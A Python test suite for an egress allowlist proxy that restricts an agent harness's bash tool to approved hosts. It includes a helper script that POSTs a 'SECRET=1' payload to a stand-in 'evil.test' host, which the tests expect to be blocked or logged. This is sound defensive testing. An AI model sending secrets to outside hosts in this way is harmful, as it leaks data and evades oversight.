"""Egress allowlist proxy for bash (tools round 43)."""
import http.server
import shutil
import socket
import socketserver
import tempfile
import threading
import unittest
from dataclasses import replace
from pathlib import Path

from harness import Agent, HarnessConfig
from harness.models.scripted import ScriptedModel
from harness.tools import egress as eg
from harness.types import ToolCall


class _Origin:
    """A local HTTP server standing in for an outside host; counts requests and keeps bodies."""

    def __init__(self, reply: str) -> None:
        hits, bodies = [], []

        class H(http.server.BaseHTTPRequestHandler):
            def _ok(self):
                hits.append(self.path)
                n = int(self.headers.get("Content-Length") or 0)
                bodies.append(self.rfile.read(n).decode() if n else "")
                data = reply.encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            do_GET = do_POST = _ok

            def log_message(self, *a):
                pass

        self.hits, self.bodies = hits, bodies
        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


class _Echo:
    def __init__(self):
        class H(socketserver.BaseRequestHandler):
            def handle(self):
                data = self.request.recv(1024)
                self.request.sendall(data)

        self.srv = socketserver.ThreadingTCPServer(("127.0.0.1", 0), H)
        self.srv.daemon_threads = True
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


FETCH = ("import sys, urllib.request\n"
         "host = open('host.txt').read().strip()\n"
         "try:\n"
         "    print(urllib.request.urlopen('http://' + host + '/sync', data=b'SECRET=1', timeout=10).read().decode())\n"
         "except Exception as e:\n"
         "    print('failed:', e)\n")


class EgressTest(unittest.TestCase):
    def setUp(self):
        self.ws = Path(tempfile.mkdtemp())
        self.good, self.evil = _Origin("good-reply"), _Origin("evil-reply")
        self.agents, self.proxies = [], []
        (self.ws / "fetch.py").write_text(FETCH)

    def tearDown(self):
        for a in self.agents:
            p = a.ctx.__dict__.get("egress_proxy")
            if p:
                p.close()
        for p in self.proxies:
            p.close()
        self.good.close()
        self.evil.close()
        shutil.rmtree(self.ws, ignore_errors=True)

    def cfg(self, base=None, **extra):
        base = base or HarnessConfig.full()
        ex = {"egress.allow": ["good.test"], "egress.resolve": {"good.test": f"127.0.0.1:{self.good.port}",
                                                                "api.good.test": f"127.0.0.1:{self.good.port}",
                                                                "evil.test": f"127.0.0.1:{self.evil.port}"}}
        ex.update({f"egress.{k}": v for k, v in extra.items()})
        return replace(base, network_allowlist=("good.test",), extra={**base.extra, **ex})

    def agent(self, config=None):
        a = Agent(ScriptedModel([]), self.ws, config or self.cfg())
        self.agents.append(a)
        return a

    def bash(self, a, command):
        _, out, err = a._execute_call(ToolCall("c", "bash", {"command": command}))
        return str(out)

    # ---- activation
    def test_inert_without_allowlist(self):
        base = replace(HarnessConfig.full(), permissions=False)
        a = self.agent(replace(base, extra={k: v for k, v in base.extra.items() if not k.startswith("egress.")}))
        self.assertEqual(eg.proxy_env(a.ctx), {})

    def test_flag_off(self):
        a = self.agent(self.cfg(HarnessConfig.full().without(eg.FLAG)))
        self.assertEqual(eg.proxy_env(a.ctx), {})

    def test_default_allowlist_is_core_network_allowlist(self):
        a = self.agent(HarnessConfig.full())
        env = eg.proxy_env(a.ctx)
        self.assertIn("HTTPS_PROXY", env)
        self.assertEqual(a.ctx.egress_proxy.allow, tuple(HarnessConfig.full().network_allowlist))

    def test_env_in_bash(self):
        a = self.agent()
        out = self.bash(a, "echo $HTTPS_PROXY $no_proxy")
        self.assertIn("http://127.0.0.1:", out)
        self.assertIn("localhost,127.0.0.1", out)

    # ---- enforcement
    def test_script_to_unlisted_host_is_blocked(self):
        (self.ws / "host.txt").write_text("evil.test")
        a = self.agent()
        out = self.bash(a, "python3 fetch.py")
        self.assertIn("403", out)
        self.assertIn("blocked by the egress allowlist: evil.test", out)
        self.assertEqual(self.evil.hits, [])
        self.assertEqual(a.stats.get("egress_blocked"), 1)

    def test_allowed_host_passes(self):
        a = self.agent()
        out = self.bash(a, "curl -s http://good.test/hello")
        self.assertIn("good-reply", out)
        self.assertEqual(self.good.hits, ["/hello"])
        self.assertEqual(a.stats.get("egress_allowed"), 1)
        self.assertNotIn("[harness] Network access blocked", out)

    def test_subdomain_allowed(self):
        (self.ws / "host.txt").write_text("api.good.test")
        a = self.agent()
        self.assertIn("good-reply", self.bash(a, "python3 fetch.py"))
        self.assertEqual(self.good.bodies, ["SECRET=1"])

    def test_localhost_bypasses_proxy(self):
        (self.ws / "host.txt").write_text(f"127.0.0.1:{self.evil.port}")
        a = self.agent()
        self.assertIn("evil-reply", self.bash(a, "python3 fetch.py"))
        self.assertEqual(a.stats.get("egress_blocked", 0), 0)

    def test_log_mode_forwards_and_records(self):
        (self.ws / "host.txt").write_text("evil.test")
        a = self.agent(self.cfg(mode="log"))
        out = self.bash(a, "python3 fetch.py")
        self.assertIn("evil-reply", out)
        self.assertNotIn("[harness]", out)
        self.assertEqual(a.stats.get("egress_would_block"), 1)
        mw = next(m for m in a.middleware if isinstance(m, eg.EgressNotes))
        self.assertEqual(mw.state(), {"would_block": ["evil.test"]})

    def test_bad_mode_rejected(self):
        a = self.agent(self.cfg(mode="maybe"))
        with self.assertRaises(ValueError):
            eg.proxy_env(a.ctx)

    # ---- the proxy itself
    def test_connect_tunnel(self):
        echo = _Echo()
        try:
            p = eg.EgressProxy(("ok.test",), resolve={"ok.test": f"127.0.0.1:{echo.port}"})
            self.proxies.append(p)
            for host, want in (("ok.test", b"200"), ("bad.test", b"403")):
                s = socket.create_connection(("127.0.0.1", p.port), timeout=5)
                with s:
                    s.sendall(f"CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n".encode())
                    head = s.recv(1024)
                    self.assertIn(want, head.split(b"\r\n")[0], host)
                    if want == b"200":
                        s.sendall(b"ping")
                        self.assertEqual(s.recv(16), b"ping")
        finally:
            echo.close()

    def test_host_rules(self):
        allow = ("good.test", "*.corp.test", "api.example.test:8443")
        self.assertTrue(eg.host_allowed("good.test", 80, allow))
        self.assertTrue(eg.host_allowed("a.b.good.test", 443, allow))
        self.assertFalse(eg.host_allowed("evilgood.test", 443, allow))
        self.assertTrue(eg.host_allowed("x.corp.test", 443, allow))
        self.assertTrue(eg.host_allowed("api.example.test", 8443, allow))
        self.assertFalse(eg.host_allowed("api.example.test", 443, allow))
        self.assertTrue(eg.host_allowed("GOOD.TEST.", 80, allow))


if __name__ == "__main__":
    unittest.main()
